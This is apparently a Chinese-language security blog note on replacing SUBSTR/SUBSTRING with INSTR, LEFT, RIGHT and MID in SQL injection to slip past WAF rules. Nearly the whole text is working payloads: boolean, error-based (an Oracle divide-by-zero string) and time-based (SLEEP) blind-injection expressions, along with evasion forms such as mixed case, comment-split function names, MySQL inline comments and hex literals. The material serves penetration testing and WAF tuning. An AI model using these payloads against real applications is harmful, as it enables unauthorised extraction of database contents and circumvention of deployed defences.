---
title: SQL注入里如何替代SUBSTR()、SUBSTRING()绕过WAF——INSTR()、LEFT()、RIGHT()、MID()
published: 2026-12-25T09:00:00+08:00
description: SQL注入里如何替代SUBSTR()、SUBSTRING()绕过WAF
tags:
  - 笔记
category: 笔记（网安）
draft: false
pinned: false
lang: zh-CN
author: Ynm
comment: true
---
在SQL注入的实战场景中，`SUBSTR` 和 `SUBSTRING` 的关系可以概括为：**功能上高度相似，但在不同数据库中兼容性和细节有差异。**

- **`SUBSTRING` 是SQL标准函数**：它被定义在ANSI SQL标准中（SQL:1992），语法更规范，支持 `SUBSTRING(string FROM start FOR length)` 这种标准写法。
- **`SUBSTR` 是更古老的“方言”**：它最初是Oracle等数据库使用的简写形式，后来被许多数据库广泛兼容。

**WAF绕过与同义词替换**：WAF规则通常只拦截其中一个函数名。如果 `SUBSTRING` 被拦截，可以尝试替换为 `SUBSTR`；反之亦然。这是最基础的绕过手法之一。


下面把 **`INSTR`、`LEFT`、`RIGHT`、`MID`** 统一整理，重点放在 **SQL 注入里如何替代 `SUBSTR` / `SUBSTRING` 绕过 WAF**。


## 一、先看总表

![](images/Pasted%20image%2020261225193706.png)


> 记忆点：  
> - `INSTR` 是**定位**，不是截取。  
> - `LEFT/RIGHT` 是**从两端截**。  
> - `MID` 是 **MySQL 版的 `SUBSTRING` 同义词**。


## 二、逐个详解

### 1. `INSTR(str, substr)`

**作用**：返回 `substr` 在 `str` 中第一次出现的位置，位置从 **1** 开始，找不到返回 **0**。

```sql wrap
SELECT INSTR('root@localhost', 'r');  -- 1
SELECT INSTR('root@localhost', 'o');  -- 2
SELECT INSTR('root@localhost', 'x');  -- 0
```

**注意参数顺序**：先原字符串，后要找的子串。

**注入示例：**
```sql wrap
-- 判断 user() 第一个字符是不是 r
INSTR(user(), 'r') = 1

-- 十六进制写法，绕过对 'r' 的简单匹配
INSTR(user(), 0x72) = 1

-- 判断 database() 是否包含 sec
INSTR(database(), 'sec') > 0
```

**报错盲注示例（你之前看的 Oracle 思路）：**
```sql wrap
1'||+1/(instr(user,'b')-1)||'
```
如果 `user` 第一个字符是 `b`，`instr=1`，`1-1=0`，触发除零报错。

**跨库差异：**
- MySQL：`INSTR(str, substr)`
- Oracle：`INSTR(str, substr [, pos [, occurrence]])`，功能更强
- SQLite：`INSTR(str, substr)`
- SQL Server：没有 `INSTR`，用 `CHARINDEX(substr, str)`，**参数顺序相反**
- PostgreSQL：没有 `INSTR`，用 `STRPOS(str, substr)` 或 `POSITION(substr IN str)`

**容易混：** MySQL 的 `LOCATE(substr, str)` 参数顺序和 `INSTR` **相反**：
```sql wrap
LOCATE('r', 'root') = 1
INSTR('root', 'r') = 1
```


### 2. `LEFT(str, len)`

**作用**：从字符串左边取 `len` 个字符。

```sql wrap
SELECT LEFT('security', 1);  -- 's'
SELECT LEFT('security', 3);  -- 'sec'
```

**注入示例：**
```sql wrap
LEFT(database(), 1) = 's'
LEFT(database(), 3) = 'sec'
ASCII(LEFT(database(), 1)) = 115
LEFT(user(), 1) = 0x72
```

**盲注里很常用**：如果你只需要逐位猜**前缀**，可以先用 `LEFT`；猜第 N 位时不太方便，要配合 `RIGHT` 或 `MID`。

**注意：**
- `LEFT` 在 MySQL 里也是 `LEFT JOIN` 的关键字，但写成 `LEFT(str,1)` 函数形式通常能解析；WAF 过滤时可以用空格/注释拆开：
  ```sql wrap
  LEFT/**/(database(),1)
  ```
- Oracle **没有 `LEFT` 函数**，用 `SUBSTR(str, 1, len)`。
- SQLite 没有原生 `LEFT`，用 `SUBSTR(str, 1, len)`。
- MySQL 中 `LEFT(str, -1)` 之类负长度返回空串，别乱用负数。



### 3. `RIGHT(str, len)`

**作用**：从字符串右边取 `len` 个字符。

```sql wrap
SELECT RIGHT('security', 1);  -- 'y'
SELECT RIGHT('security', 3);  -- 'ity'
```

**注入示例：**
```sql wrap
RIGHT(database(), 1) = 'y'
ASCII(RIGHT(database(), 1)) = 121
```

**常见组合：`RIGHT` + `REVERSE` 取首字符**

如果 `LEFT` 被 WAF 拦，可以这样绕：
```sql wrap
RIGHT(REVERSE(database()), 1) = 's'
```
因为：
```text wrap
database() = 'security'
REVERSE    = 'ytiruces'
RIGHT(...,1)= 's'  -- 正好是原字符串第一个字符
```

**注意：**
- Oracle、SQLite 没有原生 `RIGHT`。
- 猜中间某个字符用 `RIGHT` 不如 `MID`/`SUBSTR` 方便。

### 4. `MID(str, pos, len)`

**作用**：从位置 `pos` 开始，截取 `len` 个字符。  
在 MySQL 里，**`MID()` 是 `SUBSTRING()` / `SUBSTR()` 的同义词**。

```sql wrap
SELECT MID('security', 1, 1);  -- 's'
SELECT MID('security', 2, 1);  -- 'e'
SELECT MID('security', 1, 3);  -- 'sec'
```

**注入示例：**
```sql wrap
MID(database(), 1, 1) = 's'
MID(database(), 2, 1) = 'e'
ASCII(MID(database(), 2, 1)) = 101
```

**为什么适合绕过：**
WAF 常拦 `SUBSTR` / `SUBSTRING`，但容易漏掉 `MID`：
```sql wrap
SUBSTR(database(),1,1)      -- 被拦
SUBSTRING(database(),1,1)   -- 被拦
MID(database(),1,1)         -- 可能放行
```

配合注释拆函数名：
```sql wrap
MID/**/(database(),1,1)
```

**注意：**
- `MID` 主要在 **MySQL/MariaDB** 里可用。
- Oracle / SQL Server / PostgreSQL **没有 `MID` 函数**，别乱用。
- 位置从 1 开始；MySQL 里 `MID(str, 0, 1)` 可能返回空串，别写 0。


## 三、怎么用它们替代 `SUBSTR` / `SUBSTRING`

假设原始 Payload：

```sql wrap
SUBSTRING(database(),1,1)='s'
```

可以替换成：

```sql wrap
-- MySQL：MID
MID(database(),1,1)='s'

-- MySQL / SQL Server / PostgreSQL：LEFT
LEFT(database(),1)='s'

-- 首字符 + 反转
RIGHT(REVERSE(database()),1)='s'

-- MySQL / Oracle / SQLite：INSTR 判断位置
INSTR(database(),'s')=1

-- 十六进制值
MID(database(),1,1)=0x73
LEFT(database(),1)=0x73
INSTR(database(),0x73)=1
```

逐位猜第 N 个字符：
```sql wrap
MID(database(),N,1)='x'
SUBSTRING(database(),N,1)='x'
SUBSTR(database(),N,1)='x'
```

`LEFT` 只适合前缀，`RIGHT` 适合末尾，`MID` 最适合任意位置。

**注意：用 `LEFT` 也可以猜完整字符串，但方式不同：**

比如 `user()` 是 `root@localhost`：

```sql wrap
LEFT(user(),1)=0x72          -- r
LEFT(user(),2)=0x726f        -- ro
LEFT(user(),3)=0x726f6f      -- roo
LEFT(user(),4)=0x726f6f74    -- root
```

## 四、WAF 绕过常见写法

### 1. 大小写混合
```sql wrap
mId(database(),1,1)='s'
LeFt(database(),1)='s'
iNsTr(user(),0x72)=1
```

### 2. 注释拆函数名
```sql wrap
MID/**/(database(),1,1)='s'
LEFT/**/(database(),1)='s'
INSTR/**/(user(),0x72)=1
```

### 3. 内联注释包裹函数名（MySQL）
```sql wrap
/*!50000MID*/(database(),1,1)='s'
/*!50000LEFT*/(database(),1)='s'
```

### 4. 十六进制代替引号
```sql wrap
MID(database(),1,1)=0x73
INSTR(user(),0x72)=1
```

### 5. 配合 `LIKE` / `RLIKE` / `REGEXP`
```sql wrap
user() LIKE 'r%'
user() RLIKE '^r'
LEFT(database(),1) LIKE 0x73
```

### 6. 配合报错/布尔/时间
```sql wrap
IF(LEFT(database(),1)='s', SLEEP(5), 0)
CASE WHEN MID(database(),1,1)=0x73 THEN 1 ELSE exp(710) END
1'||+1/(instr(user,'b')-1)||'
```